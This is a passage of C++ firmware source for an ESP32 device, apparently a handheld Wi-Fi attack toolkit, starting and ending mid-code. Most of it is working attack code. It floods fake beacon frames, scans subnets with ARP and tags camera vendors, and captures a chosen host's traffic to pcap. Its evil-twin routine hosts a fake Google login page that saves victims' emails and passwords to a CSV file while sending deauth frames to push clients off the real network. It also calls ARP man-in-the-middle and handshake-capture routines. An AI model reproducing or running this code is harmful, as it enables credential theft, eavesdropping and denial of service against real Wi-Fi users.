    packet[idx++] = 0x00; packet[idx++] = 0x00;

    memset(packet + idx, 0, 8); idx += 8;
    packet[idx++] = 0x64; packet[idx++] = 0x00;
    packet[idx++] = 0x11; packet[idx++] = 0x04;

    packet[idx++] = 0x00;
    uint8_t len = strlen(ssid);
    if (len > 32) len = 32;
    packet[idx++] = len;
    memcpy(packet + idx, ssid, len); idx += len;

    packet[idx++] = 0x01; packet[idx++] = 0x08;
    packet[idx++] = 0x82; packet[idx++] = 0x84; packet[idx++] = 0x8b; packet[idx++] = 0x96;
    packet[idx++] = 0x24; packet[idx++] = 0x30; packet[idx++] = 0x48; packet[idx++] = 0x6c;

    packet[idx++] = 0x03; packet[idx++] = 0x01;
    packet[idx++] = ch;

    esp_wifi_80211_tx(WIFI_IF_STA, packet, idx, false);
}

void recon_request_beacon_spam(const char ssids[][BEACON_SSID_LEN], int count) {
    beacon_ssid_count = (count > BEACON_SSID_COUNT) ? BEACON_SSID_COUNT : count;
    for (int i = 0; i < beacon_ssid_count; i++) {
        strncpy(beacon_ssids[i], ssids[i], BEACON_SSID_LEN - 1);
        beacon_ssids[i][BEACON_SSID_LEN - 1] = '\0';
    }
    flag_beacon_spam = true;
}

static void start_beacon_spam(void) {
    was_web_server_active = web_server_is_active();
    Serial.printf("[RECON] Starting Beacon Spam: %d SSIDs\n", beacon_ssid_count);
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(50);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
    beacon_last_send_ms = 0;
    state = RECON_BEACON_SPAMMING;
}

static void poll_beacon_spam(void) {
    uint32_t now = millis();
    if (now - beacon_last_send_ms < 100) return;
    beacon_last_send_ms = now;
    for (int i = 0; i < beacon_ssid_count; i++) {
        send_beacon(beacon_ssids[i], 1);
    }
}

static const char* oui_vendor(const uint8_t* mac) {
    if (mac[0] & 0x02) {
        return "Private MAC";
    }
    char oui[9];
    snprintf(oui, sizeof(oui), "%02X:%02X:%02X", mac[0], mac[1], mac[2]);
    struct OuiEntry { const char* prefix; const char* name; };
    static const OuiEntry db[] = {

        {"44:A6:42","Hikvision"},{"70:B3:17","Hikvision"},{"9C:14:63","Hikvision"},
        {"BC:AD:28","Hikvision"},{"E4:58:B8","Hikvision"},{"CC:2D:83","Hikvision"},
        {"00:0B:3F","Dahua"},    {"3C:EF:8C","Dahua"},    {"54:4A:16","Dahua"},
        {"90:02:A9","Dahua"},    {"9C:B2:B2","Dahua"},    {"BC:32:5B","Dahua"},
        {"00:62:6E","Foscam"},   {"E0:B9:E5","Foscam"},
        {"D4:A6:51","Tuya"},     {"18:69:D8","Tuya"},     {"84:E1:53","Tuya"},
        {"EC:71:DB","Reolink"},  {"F4:DE:AF","Reolink"},
        {"2C:AA:8E","Wyze"},     {"A4:DA:22","Wyze"},
        {"B0:F1:EC","Xiongmai"}, {"00:12:12","Xiongmai"},

        {"24:6F:28","Espressif"},{"D8:3A:DD","Espressif"},{"48:3F:DA","Espressif"},
        {"7C:9E:BD","Espressif"},{"8C:AA:B5","Espressif"},{"A0:20:A6","Espressif"},
        {"A4:CF:12","Espressif"},{"C0:49:EF","Espressif"},{"C4:4F:33","Espressif"},
        {"E0:5A:1B","Espressif"},{"E8:9F:6D","Espressif"},{"E8:DB:84","Espressif"},

        {"DC:A6:32","Raspberry Pi"},{"B8:27:EB","Raspberry Pi"},{"E4:5F:01","Raspberry Pi"},
        {"2C:CF:67","Raspberry Pi"},

        {"50:C7:BF","TP-Link"},  {"98:DE:D0","TP-Link"},  {"D8:07:B6","TP-Link"},
        {"00:14:D1","Trendnet"}, {"00:1F:3F","Netgear"},  {"00:24:B2","Netgear"},
        {"C0:3F:0E","Netgear"},  {"00:18:0A","Cisco"},    {"00:1A:30","Cisco"},
        {"00:23:04","Cisco"},    {"00:1B:11","D-Link"},   {"00:24:01","D-Link"},
        {"00:18:F8","Linksys"},  {"00:23:69","Linksys"},  {"00:1A:2B","Asus"},
        {"38:D5:47","Asus"},     {"D8:50:E6","Asus"},

        {"18:3A:2D","Amazon"},   {"F0:27:65","Amazon"},   {"FC:65:DE","Amazon"},
        {"B4:75:0E","Apple"},    {"98:01:A7","Apple"},    {"00:03:93","Apple"},
        {"00:0A:27","Apple"},    {"00:14:51","Apple"},    {"00:1E:52","Apple"},
        {"04:26:65","Apple"},    {"0C:4D:E9","Apple"},    {"10:93:E9","Apple"},
        {"14:10:9F","Apple"},    {"24:A0:74","Apple"},    {"34:15:9E","Apple"},
        {"40:30:04","Apple"},    {"58:55:CA","Apple"},    {"68:AE:20","Apple"},
        {"70:11:24","Apple"},    {"78:31:C1","Apple"},    {"84:29:99","Apple"},
        {"90:27:E4","Apple"},    {"A4:5E:60","Apple"},    {"B8:09:8A","Apple"},
        {"C8:1E:E7","Apple"},    {"E0:51:63","Apple"},    {"F0:18:98","Apple"},
        {"FC:25:3F","Apple"},
        {"00:00:F0","Samsung"},  {"00:07:AB","Samsung"},  {"00:12:47","Samsung"},
        {"00:1F:CC","Samsung"},  {"14:BB:6E","Samsung"},  {"30:85:A9","Samsung"},
        {"48:D7:05","Samsung"},  {"50:CC:F8","Samsung"},  {"80:92:9F","Samsung"},
        {"90:18:7C","Samsung"},  {"A0:0B:BA","Samsung"},  {"B0:70:2D","Samsung"},
        {"BC:47:60","Samsung"},  {"D4:61:9D","Samsung"},  {"E0:66:78","Samsung"},
        {"FC:1D:43","Samsung"},
        {"00:1A:11","Google"},   {"3C:5C:C4","Google"},   {"54:60:09","Google"},
        {"64:16:66","Google"},   {"70:3D:15","Google"},   {"A4:77:33","Google"},
        {"D8:24:BD","Google"},   {"E8:06:A6","Google"},   {"F8:0F:F9","Google"},
        {"00:EC:0A","Xiaomi"},   {"1C:52:16","Xiaomi"},   {"28:6C:07","Xiaomi"},
        {"38:A4:ED","Xiaomi"},   {"50:EC:50","Xiaomi"},   {"64:CC:2E","Xiaomi"},
        {"7C:1D:D9","Xiaomi"},   {"8C:BE:BE","Xiaomi"},   {"9C:99:A0","Xiaomi"},
        {"AC:C1:EE","Xiaomi"},   {"C8:0E:14","Xiaomi"},   {"F0:23:B9","Xiaomi"},
        {"00:18:82","Huawei"},   {"24:9E:AB","Huawei"},   {"3C:CD:36","Huawei"},
        {"4C:8B:EF","Huawei"},   {"5C:43:F6","Huawei"},   {"70:54:F5","Huawei"},
        {"80:38:BC","Huawei"},   {"90:17:AC","Huawei"},   {"AC:85:3D","Huawei"},
        {"CC:20:E8","Huawei"},   {"E4:35:18","Huawei"},   {"F4:5C:89","Huawei"},

        {"00:13:E8","Intel"},    {"00:15:00","Intel"},    {"00:1F:3C","Intel"},
        {"18:5E:0F","Intel"},    {"28:16:AD","Intel"},    {"34:13:E8","Intel"},
        {"48:89:E7","Intel"},    {"70:54:B4","Intel"},    {"80:86:F2","Intel"},
        {"98:5A:EB","Intel"},    {"A4:4E:31","Intel"},    {"B4:2E:99","Intel"},
        {"00:E0:4C","Realtek"},  {"52:54:00","Realtek"},  {"E0:CB:4E","Realtek"},
        {"00:03:FF","Microsoft"},{"00:15:5D","Microsoft"},{"00:50:F2","Microsoft"},
        {"00:08:02","Hewlett-P"},{"00:0F:20","Hewlett-P"},{"00:17:08","Hewlett-P"},
        {"00:1A:4B","Hewlett-P"},{"00:22:64","Hewlett-P"},{"00:14:22","Dell"},
        {"00:1F:29","Dell"},     {"00:25:64","Dell"},     {"B8:CA:3A","Dell"},
        {"00:12:FE","Lenovo"},   {"00:1A:6B","Lenovo"},   {"74:E1:B6","Lenovo"},
        {"A4:17:31","Lenovo"},

        {"00:0A:28","Motorola"}, {"00:14:9A","Motorola"},{"00:20:9E","Motorola"},
        {"00:22:AA","Motorola"}, {"00:24:05","Motorola"},{"EC:8A:27","Motorola"},
        {"A4:70:D6","Motorola"},

        {"00:22:F6","Oppo"},     {"0C:A6:94","Oppo"},     {"1C:62:B6","Oppo"},
        {"24:44:27","Oppo"},     {"34:0C:22","Oppo"},     {"3C:A5:81","Oppo"},
        {"5C:E8:EB","Oppo"},     {"70:A8:E3","Oppo"},     {"90:4B:D1","Oppo"},
        {"98:0C:A5","Oppo"},     {"FC:3F:7C","Oppo"},     {"E0:B9:4D","OnePlus"},
        {"88:E7:A6","OnePlus"},  {"80:EA:96","OnePlus"},  {"90:B6:86","OnePlus"},
        {"24:4B:03","OnePlus"},  {"10:D0:7A","OnePlus"},  {"94:65:2D","OnePlus"},
        {"54:FA:3E","OnePlus"},

        {"00:1C:62","LG"},       {"00:1E:B2","LG"},       {"00:26:E2","LG"},
        {"3C:BD:C5","LG"},       {"40:B0:FA","LG"},       {"58:A2:F5","LG"},
        {"6C:D6:8A","LG"},       {"98:D6:BB","LG"},       {"A8:16:D0","LG"},
        {"C4:36:6C","LG"},       {"00:01:4A","Sony"},     {"00:0A:D9","Sony"},
        {"00:13:CF","Sony"},     {"00:1E:DC","Sony"},     {"00:24:EF","Sony"},
        {"30:17:C8","Sony"},     {"70:9E:29","Sony"},     {"A8:E3:EE","Sony"},
        {"C4:3A:35","Sony"},     {"FC:0F:E6","Sony"},

        {"00:03:7F","Qualcomm"}, {"00:25:CF","Qualcomm"}, {"0C:8D:DB","Qualcomm"},
        {"40:0E:85","Qualcomm"}, {"44:A8:42","Qualcomm"}, {"5C:2E:59","Qualcomm"},
        {"84:CF:BF","Qualcomm"}, {"9C:B1:0B","Qualcomm"}, {"A4:08:EA","Qualcomm"},
        {"B0:10:41","Qualcomm"}, {"00:0A:F7","Broadcom"}, {"00:10:18","Broadcom"},
        {"00:14:A8","Broadcom"}, {"00:1B:E9","Broadcom"}, {"14:30:C6","Broadcom"},
        {"18:CF:5E","Broadcom"}, {"30:15:18","Broadcom"}, {"88:E3:AB","Broadcom"},
        {"B8:E6:25","Broadcom"}, {"EC:1D:7F","Broadcom"}, {"00:0C:E7","MediaTek"},
        {"1C:3B:F3","MediaTek"}, {"3C:33:00","MediaTek"}, {"74:4D:28","MediaTek"},
        {"CC:3B:5F","MediaTek"},
        {nullptr, nullptr}
    };
    for (int i = 0; db[i].prefix; i++) {
        if (strncmp(oui, db[i].prefix, 8) == 0) return db[i].name;
    }
    return "Unknown";
}

static void start_arp_scan(void) {
    arp_count = 0;
    arp_scan_idx = 0;
    arp_collecting = false;
    arp_last_send_ms = 0;
    arp_waiting_wifi = false;

    if (WiFi.status() == WL_CONNECTED) {
        IPAddress local = WiFi.localIP();
        IPAddress mask  = WiFi.subnetMask();
        arp_base = ((uint32_t)local) & ((uint32_t)mask);
        Serial.printf("[ARP] Already connected. Scanning subnet %d.%d.%d.%d\n",
            local[0] & mask[0], local[1] & mask[1],
            local[2] & mask[2], local[3] & mask[3]);
    } else {
        time_sync_load_networks();
        int nc = time_sync_get_saved_network_count();
        String ssid = "", pass = "";
        bool hidden = false;
        bool found_valid = false;
        for (int i = 0; i < nc; i++) {
            String s, p;
            bool h;
            if (time_sync_get_saved_network(i, s, p, h)) {
                if (s.length() > 0 && s != "YourSSID") {
                    ssid = s;
                    pass = p;
                    hidden = h;
                    found_valid = true;
                    break;
                }
            }
        }

        WiFi.mode(WIFI_STA);
        if (found_valid) {
            Serial.printf("[ARP] Connecting to saved network '%s'...\n", ssid.c_str());
            if (hidden)
                WiFi.begin(ssid.c_str(), pass.c_str(), 0, nullptr, true);
            else
                WiFi.begin(ssid.c_str(), pass.c_str());
        } else {
            Serial.println("[ARP] No custom saved network in time_sync, attempting auto-connect via SDK...");
            WiFi.begin();
        }
        arp_waiting_wifi = true;
        arp_wifi_start_ms = millis();
    }
    state = RECON_ARP_SCANNING;
}

static void poll_arp_scan(void) {
    uint32_t now = millis();

    if (arp_waiting_wifi) {
        wl_status_t st = WiFi.status();
        if (st == WL_CONNECTED) {
            arp_waiting_wifi = false;
            IPAddress local = WiFi.localIP();
            IPAddress mask  = WiFi.subnetMask();
            arp_base = ((uint32_t)local) & ((uint32_t)mask);
            Serial.printf("[ARP] WiFi connected! Scanning subnet %d.%d.%d.%d\n",
                local[0]&mask[0], local[1]&mask[1],
                local[2]&mask[2], local[3]&mask[3]);
        } else if (now - arp_wifi_start_ms > ARP_WIFI_TIMEOUT_MS) {
            Serial.println("[ARP] WiFi connection timeout, aborting");
            WiFi.disconnect(false);
            WiFi.mode(WIFI_OFF);
            arp_waiting_wifi = false;
            state = RECON_IDLE;
        }
        return;
    }

    if (!arp_collecting) {
        if (now - arp_last_send_ms < ARP_SEND_INTERVAL_MS) return;
        arp_last_send_ms = now;
        if (arp_scan_idx < 254) {
            struct netif* iface = netif_default;
            if (iface) {
                ip4_addr_t target;

                uint32_t net_le = arp_base;
                uint8_t a0 = (net_le      ) & 0xFF;
                uint8_t a1 = (net_le >>  8) & 0xFF;
                uint8_t a2 = (net_le >> 16) & 0xFF;
                uint8_t host_idx = (uint8_t)(arp_scan_idx + 1);

                target.addr = (uint32_t)a0 | ((uint32_t)a1 << 8) | ((uint32_t)a2 << 16) | ((uint32_t)host_idx << 24);
                LOCK_TCPIP_CORE();
                etharp_request(iface, &target);
                UNLOCK_TCPIP_CORE();
                Serial.printf("[ARP] -> %d.%d.%d.%d\n", a0, a1, a2, host_idx);
            }
            arp_scan_idx++;
        } else {
            arp_collecting = true;
            arp_collect_start_ms = now;
            Serial.println("[ARP] Requests sent, collecting replies...");
        }
    } else {
        if (now - arp_collect_start_ms < ARP_COLLECT_WAIT_MS) return;
        struct netif* iface = netif_default;
        if (iface) {
            uint32_t net_le = arp_base;
            uint8_t a0 = (net_le      ) & 0xFF;
            uint8_t a1 = (net_le >>  8) & 0xFF;
            uint8_t a2 = (net_le >> 16) & 0xFF;
            LOCK_TCPIP_CORE();
            for (int h = 1; h <= 254 && arp_count < MAX_ARP_RESULTS; h++) {
                ip4_addr_t target;
                uint8_t host_idx = (uint8_t)h;
                target.addr = (uint32_t)a0 | ((uint32_t)a1 << 8) | ((uint32_t)a2 << 16) | ((uint32_t)host_idx << 24);
                struct eth_addr* found_mac = nullptr;
                const ip4_addr_t* found_ip  = nullptr;
                int idx = etharp_find_addr(iface, &target, &found_mac, &found_ip);
                if (idx >= 0 && found_mac) {
                    ArpDevice& d = arp_results[arp_count];
                    snprintf(d.ip, sizeof(d.ip), "%u.%u.%u.%u", a0, a1, a2, host_idx);
                    snprintf(d.mac, sizeof(d.mac), "%02X:%02X:%02X:%02X:%02X:%02X",
                        found_mac->addr[0],found_mac->addr[1],found_mac->addr[2],
                        found_mac->addr[3],found_mac->addr[4],found_mac->addr[5]);
                    strncpy(d.vendor, oui_vendor(found_mac->addr), sizeof(d.vendor)-1);
                    d.vendor[sizeof(d.vendor)-1] = '\0';
                    Serial.printf("[ARP] Host: %s  %s  [%s]\n", d.ip, d.mac, d.vendor);
                    arp_count++;
                }
            }
            UNLOCK_TCPIP_CORE();
        }
        Serial.printf("[ARP] Done: %d hosts found\n", arp_count);
        state = RECON_IDLE;
    }
}

static void IRAM_ATTR ip_sniff_cb(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_DATA) return;
    wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
    uint8_t* frame = pkt->payload;
    uint16_t len   = pkt->rx_ctrl.sig_len;
    if (len < 36) return;

    uint8_t frame_subtype = (frame[0] >> 4) & 0x0F;
    uint8_t frame_type    = (frame[0] >> 2) & 0x03;
    if (frame_type != 2) return;

    bool has_qos = (frame_subtype & 0x08) != 0;
    int hdr_len = has_qos ? 26 : 24;
    if (len < (uint16_t)(hdr_len + 8 + 20)) return;

    uint8_t* llc = frame + hdr_len;
    if (llc[0] != 0xAA || llc[1] != 0xAA || llc[6] != 0x08 || llc[7] != 0x00) return;

    uint8_t* ip_hdr = llc + 8;
    if ((ip_hdr[0] >> 4) != 4) return;

    char src_ip[16], dst_ip[16];
    snprintf(src_ip, sizeof(src_ip), "%u.%u.%u.%u",
        ip_hdr[12],ip_hdr[13],ip_hdr[14],ip_hdr[15]);
    snprintf(dst_ip, sizeof(dst_ip), "%u.%u.%u.%u",
        ip_hdr[16],ip_hdr[17],ip_hdr[18],ip_hdr[19]);

    const char* remote = nullptr;
    if (strcmp(src_ip, sniff_target_ip) == 0) remote = dst_ip;
    else if (strcmp(dst_ip, sniff_target_ip) == 0) remote = src_ip;
    if (!remote) return;

    for (int i = 0; i < sniff_unique_ip_count; i++) {
        if (strcmp(sniff_unique_ips[i], remote) == 0) return;
    }
    if (sniff_unique_ip_count < MAX_SNIFF_IPS) {
        strncpy(sniff_unique_ips[sniff_unique_ip_count], remote, 15);
        sniff_unique_ips[sniff_unique_ip_count][15] = '\0';
        sniff_unique_ip_count++;
    }

    if (!pcap_ring) return;
    int next_head = (pcap_ring_head + 1) % PCAP_RING_COUNT;
    if (next_head == pcap_ring_tail) return;

    PcapRingEntry& e = pcap_ring[pcap_ring_head];
    int64_t us = esp_timer_get_time();
    e.ts_sec  = (uint32_t)(us / 1000000ULL);
    e.ts_usec = (uint32_t)(us % 1000000ULL);
    e.len     = (len > PCAP_RING_MAXPKT) ? PCAP_RING_MAXPKT : len;
    memcpy(e.data, frame, e.len);
    pcap_ring_head = next_head;
}

static void poll_ip_sniff(void) {
    if (!pcap_ring) return;
    while (pcap_ring_tail != pcap_ring_head) {
        PcapRingEntry& e = pcap_ring[pcap_ring_tail];
        if (sniff_pcap_file) {
            uint8_t ph[16];
            uint32_t cap = e.len;
            memcpy(ph+0,  &e.ts_sec,  4);
            memcpy(ph+4,  &e.ts_usec, 4);
            memcpy(ph+8,  &cap,       4);
            memcpy(ph+12, &cap,       4);
            sniff_pcap_file.write(ph, 16);
            sniff_pcap_file.write(e.data, cap);
            pcap_flush_counter++;
            if (pcap_flush_counter >= 20) {
                sniff_pcap_file.flush();
                pcap_flush_counter = 0;
            }
        }
        pcap_ring_tail = (pcap_ring_tail + 1) % PCAP_RING_COUNT;
    }
}

static void start_ip_sniff(void) {
    if (WiFi.status() != WL_CONNECTED) {
        Serial.println("[SNIFF] Not connected, aborting");
        return;
    }
    sniff_unique_ip_count = 0;
    memset(sniff_unique_ips, 0, sizeof(sniff_unique_ips));
    Serial.printf("[SNIFF] Target: %s\n", sniff_target_ip);

    if (!SD.exists("/traffic")) SD.mkdir("/traffic");
    char safe_ip[16];
    strncpy(safe_ip, sniff_target_ip, sizeof(safe_ip)-1);
    for (int i = 0; safe_ip[i]; i++) if (safe_ip[i] == '.') safe_ip[i] = '_';
    char path[64];
    snprintf(path, sizeof(path), "/traffic/%s_%lu.pcap", safe_ip, (unsigned long)millis());
    sniff_pcap_file = SD.open(path, FILE_WRITE);
    if (sniff_pcap_file) {
        uint8_t gh[24];
        uint32_t magic=0xa1b2c3d4; uint16_t vmaj=2,vmin=4;
        int32_t tz=0; uint32_t sf=0,snap=65535,net=105;
        memcpy(gh+0,&magic,4); memcpy(gh+4,&vmaj,2); memcpy(gh+6,&vmin,2);
        memcpy(gh+8,&tz,4);   memcpy(gh+12,&sf,4);   memcpy(gh+16,&snap,4);
        memcpy(gh+20,&net,4);
        sniff_pcap_file.write(gh, 24);
        Serial.printf("[SNIFF] PCAP: %s\n", path);
    } else {
        Serial.println("[SNIFF] SD open failed, no PCAP");
    }

    if (!pcap_ring) {
        pcap_ring = (PcapRingEntry*)ps_malloc(sizeof(PcapRingEntry) * PCAP_RING_COUNT);
        if (!pcap_ring) pcap_ring = (PcapRingEntry*)malloc(sizeof(PcapRingEntry) * PCAP_RING_COUNT);
    }
    WiFi.mode(WIFI_STA);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(ip_sniff_cb);
    int ch = WiFi.channel();
    esp_wifi_set_channel(ch > 0 ? ch : 6, WIFI_SECOND_CHAN_NONE);
    pcap_ring_head = 0;
    pcap_ring_tail = 0;
    pcap_flush_counter = 0;
    state = RECON_IP_SNIFFING;
}

static void stop_ip_sniff(void) {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    vTaskDelay(pdMS_TO_TICKS(50));
    poll_ip_sniff();
    if (sniff_pcap_file) {
        sniff_pcap_file.flush();
        sniff_pcap_file.close();
    }
    pcap_ring_head = 0;
    pcap_ring_tail = 0;
    pcap_flush_counter = 0;
    Serial.printf("[SNIFF] Stopped. Unique IPs: %d\n", sniff_unique_ip_count);
    stop_deauth_and_restore();
}

void recon_request_evil_twin(const char* ssid, int channel) {
    recon_request_evil_twin_full(ssid, channel, "", "");
}

void recon_request_evil_twin_full(const char* ssid, int channel,
                                   const char* bssid,
                                   const char* html_path) {
    if (ssid) {
        strncpy(et_ssid, ssid, sizeof(et_ssid) - 1);
        et_ssid[sizeof(et_ssid) - 1] = '\0';
    } else {
        et_ssid[0] = '\0';
    }
    et_channel = channel;
    if (bssid) {
        strncpy(et_target_bssid, bssid, sizeof(et_target_bssid) - 1);
        et_target_bssid[sizeof(et_target_bssid) - 1] = '\0';
    } else {
        et_target_bssid[0] = '\0';
    }
    if (html_path) {
        strncpy(et_html_file_path, html_path, sizeof(et_html_file_path) - 1);
        et_html_file_path[sizeof(et_html_file_path) - 1] = '\0';
    } else {
        et_html_file_path[0] = '\0';
    }
    flag_evil_twin = true;
}

static void start_evil_twin_server(void) {
    was_web_server_active = web_server_is_active();
    Serial.printf("[RECON] Starting Evil Twin server for \"%s\" on CH%d\n", et_ssid, et_channel);
    web_server_stop();
    delay(300);
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);

    WiFi.softAPdisconnect(true);

    WiFi.mode(WIFI_AP_STA);
    WiFi.disconnect();
    delay(200);

    IPAddress apIP(192, 168, 4, 1);
    IPAddress gateway(192, 168, 4, 1);
    IPAddress subnet(255, 255, 255, 0);
    WiFi.softAPConfig(apIP, gateway, subnet);
    WiFi.softAP(et_ssid, NULL, et_channel, 0, 4);

    uint32_t t = millis();
    while (millis() - t < 2500) yield();

    esp_wifi_set_promiscuous(true);

    etServer = new AsyncWebServer(80);

    etServer->on("/", HTTP_GET, [](AsyncWebServerRequest *request) {
        if (strlen(et_html_file_path) > 0 && SD.exists(et_html_file_path)) {
            request->send(SD, et_html_file_path, "text/html");
        } else {
            request->send(200, "text/html", DEFAULT_GOOGLE_HTML);
        }
    });

    etServer->on("/login", HTTP_POST, [](AsyncWebServerRequest *request) {
        String email = "";
        String pass = "";
        if (request->hasParam("email", true)) email = request->getParam("email", true)->value();
        if (request->hasParam("password", true)) pass = request->getParam("password", true)->value();

        if (email.length() > 0 && pass.length() > 0) {
            Serial.printf("[EVIL TWIN] captured: %s / %s\n", email.c_str(), pass.c_str());
            snprintf(et_last_credential, sizeof(et_last_credential), "%s:%s", email.c_str(), pass.c_str());
            et_new_cred = true;

            File csv = SD.open("/evil.csv", FILE_APPEND);
            if (csv) {
                csv.printf("%u,%s,%s,%s\n", (uint32_t)(millis()/1000), et_ssid, email.c_str(), pass.c_str());
                csv.close();
            }
        }
        request->send(200, "text/html", "<h2>Authentication Error</h2><p>Please try again later.</p>");
    });

    etServer->onNotFound([](AsyncWebServerRequest *request) {
        if (strlen(et_html_file_path) > 0 && SD.exists(et_html_file_path)) {
            request->send(SD, et_html_file_path, "text/html");
        } else {
            request->send(200, "text/html", DEFAULT_GOOGLE_HTML);
        }
    });

    etServer->begin();

    dnsServer = new DNSServer();
    dnsServer->start(53, "*", WiFi.softAPIP());

    uint8_t bssid_bytes[6];
    parse_bssid(et_target_bssid, bssid_bytes);
    memcpy(deauth_frame + 10, bssid_bytes, 6);
    memcpy(deauth_frame + 16, bssid_bytes, 6);

    et_deauth_last_ms = 0;
    deauth_frames_sent = 0;
    state = RECON_EVIL_TWIN;
    Serial.printf("[RECON] Evil Twin ready. AP IP: %s\n", WiFi.softAPIP().toString().c_str());
}

static void poll_evil_twin(void) {
    if (dnsServer) {
        dnsServer->processNextRequest();
    }

    uint32_t now = millis();
    if (strlen(et_target_bssid) > 0 && (now - et_deauth_last_ms > 100)) {
        et_deauth_last_ms = now;

        for (int i = 0; i < 5; i++) {
            esp_wifi_80211_tx(WIFI_IF_STA, deauth_frame, sizeof(deauth_frame), false);
        }
        deauth_frames_sent += 5;
    }
}

static void stop_evil_twin(void) {
    Serial.println("[RECON] Stopping Evil Twin");
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    vTaskDelay(pdMS_TO_TICKS(50));

    if (dnsServer) {
        dnsServer->stop();
        delete dnsServer;
        dnsServer = nullptr;
    }
    if (etServer) {
        etServer->end();
        delete etServer;
        etServer = nullptr;
    }
    WiFi.softAPdisconnect(true);
    vTaskDelay(pdMS_TO_TICKS(100));

    if (was_web_server_active) {
        web_server_init();
    } else {
        WiFi.mode(WIFI_OFF);
    }
    state = RECON_IDLE;
}

bool recon_is_evil_twin(void) {
    return state == RECON_EVIL_TWIN;
}

bool recon_is_beacon_spamming(void) {
    return state == RECON_BEACON_SPAMMING;
}

int recon_beacon_active_count(void) {
    return beacon_ssid_count;
}

void recon_request_bitgotchi(bool active) {
    if (active && !bitgotchi_active) flag_bitgotchi_start = true;
    if (!active && bitgotchi_active)  flag_bitgotchi_stop  = true;
}

void recon_set_bitgotchi_mode(BitgotchiMode mode) {
    bitgotchi_mode = mode;
    if (mode == BITGOTCHI_HYBRID) {
        bitgotchi_target_count = 0;
        memset(bitgotchi_targets, 0, sizeof(bitgotchi_targets));
    }
}

BitgotchiMode recon_get_bitgotchi_mode(void) { return bitgotchi_mode; }
bool recon_is_bitgotchi_active(void)    { return bitgotchi_active; }
int  recon_bitgotchi_friends_count(void){ return bitgotchi_friends; }
int  recon_bitgotchi_handshakes_count(void){ return bitgotchi_handshakes; }
const char* recon_bitgotchi_last_event(void) { return bitgotchi_last_event; }
bool recon_bitgotchi_has_new_event(void) {
    bool r = bitgotchi_new_event;
    bitgotchi_new_event = false;
    return r;
}

const char* recon_et_last_cred(void) {
    return et_last_credential;
}

bool recon_et_has_new_cred(void) {
    bool r = et_new_cred;
    et_new_cred = false;
    return r;
}

void recon_request_deauth_all(void) {
    flag_deauth_all = true;
}

void recon_request_sniffer(int channel) {
    sniffer_channel = channel;
    flag_sniffer = true;
}

void recon_request_deauth_detect(void) {
    flag_deauth_detect = true;
}

int recon_deauth_detect_count(void) {
    return deauth_detected_count;
}

bool recon_is_deauth_detecting(void) {
    return state == RECON_DEAUTH_DETECTING;
}

bool recon_is_sniffing(void) {
    return state == RECON_SNIFFING || state == RECON_DEAUTH_DETECTING;
}

int recon_sniffer_packet_count(void) {
    return sniffer_packets;
}

void recon_safe_stop_all(void) {

    arp_mitm_stop();
    arp_block_stop();
    arp_block_grp_stop();

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);

    stop_ble_scan();

    if (bitgotchi_active) {
        bitgotchi_active = false;
        WiFi.softAPdisconnect(true);
        WiFi.disconnect(false);
    }

    if (state == RECON_EVIL_TWIN || dnsServer || etServer) {
        if (dnsServer) {
            dnsServer->stop();
            delete dnsServer;
            dnsServer = nullptr;
        }
        if (etServer) {
            etServer->end();
            delete etServer;
            etServer = nullptr;
        }
        WiFi.softAPdisconnect(true);
    }

    if (state == RECON_WIFI_SCANNING) {
        WiFi.scanDelete();
        wifi_scan_requested = false;
    } else if (state == RECON_DEAUTH_SENDING || state == RECON_DEAUTH_ACTIVE || state == RECON_DEAUTH_ALL ||
               state == RECON_SNIFFING || state == RECON_DEAUTH_DETECTING) {
        stop_deauth_and_restore();
    } else if (state == RECON_BEACON_SPAMMING) {
        WiFi.softAPdisconnect(true);
        stop_deauth_and_restore();
    } else if (state == RECON_ARP_SCANNING) {
        arp_waiting_wifi = false;
    } else if (state == RECON_IP_SNIFFING) {
        stop_ip_sniff();
    } else if (state == RECON_ADSB_TRACKING) {
        adsb_waiting_wifi = false;
        adsb_has_aircraft = false;
        WiFi.setSleep(true);
    }

    arp_waiting_wifi = false;
    adsb_waiting_wifi = false;
    adsb_has_aircraft = false;

    flag_wifi_scan = false;
    flag_ble_scan = false;
    flag_deauth = false;
    flag_deauth_all = false;
    flag_sniffer = false;
    flag_deauth_detect = false;
    flag_beacon_spam = false;
    flag_evil_twin = false;
    flag_arp_scan = false;
    flag_ip_sniff = false;
    flag_adsb_track = false;
    flag_bitgotchi_start = false;
    flag_bitgotchi_stop = false;

    state = RECON_IDLE;
}

void recon_service_loop(void) {
    if (flag_stop) {
        flag_stop = false;
        recon_safe_stop_all();
        if (was_web_server_active) {
            web_server_init();
            was_web_server_active = false;
        } else {
            WiFi.disconnect(false);
            WiFi.mode(WIFI_OFF);
        }
        Serial.println("[RECON] Stopped cleanly");
        return;
    }

    arp_mitm_loop();

    bool has_new_request = flag_wifi_scan || flag_ble_scan || flag_deauth || flag_deauth_all ||
                           flag_sniffer || flag_deauth_detect || flag_beacon_spam ||
                           flag_evil_twin || flag_arp_scan || flag_ip_sniff || flag_adsb_track;

    if (has_new_request && state != RECON_IDLE) {
        Serial.printf("[RECON] Auto-switching: stopping active state %d for new request\n", (int)state);

        bool req_wifi       = flag_wifi_scan;
        bool req_ble        = flag_ble_scan;
        bool req_deauth     = flag_deauth;
        bool req_deauth_all = flag_deauth_all;
        bool req_sniff      = flag_sniffer;
        bool req_detect     = flag_deauth_detect;
        bool req_beacon     = flag_beacon_spam;
        bool req_et         = flag_evil_twin;
        bool req_arp        = flag_arp_scan;
        bool req_ip         = flag_ip_sniff;
        bool req_adsb       = flag_adsb_track;

        recon_safe_stop_all();
        delay(40);

        flag_wifi_scan     = req_wifi;
        flag_ble_scan      = req_ble;
        flag_deauth        = req_deauth;
        flag_deauth_all    = req_deauth_all;
        flag_sniffer       = req_sniff;
        flag_deauth_detect = req_detect;
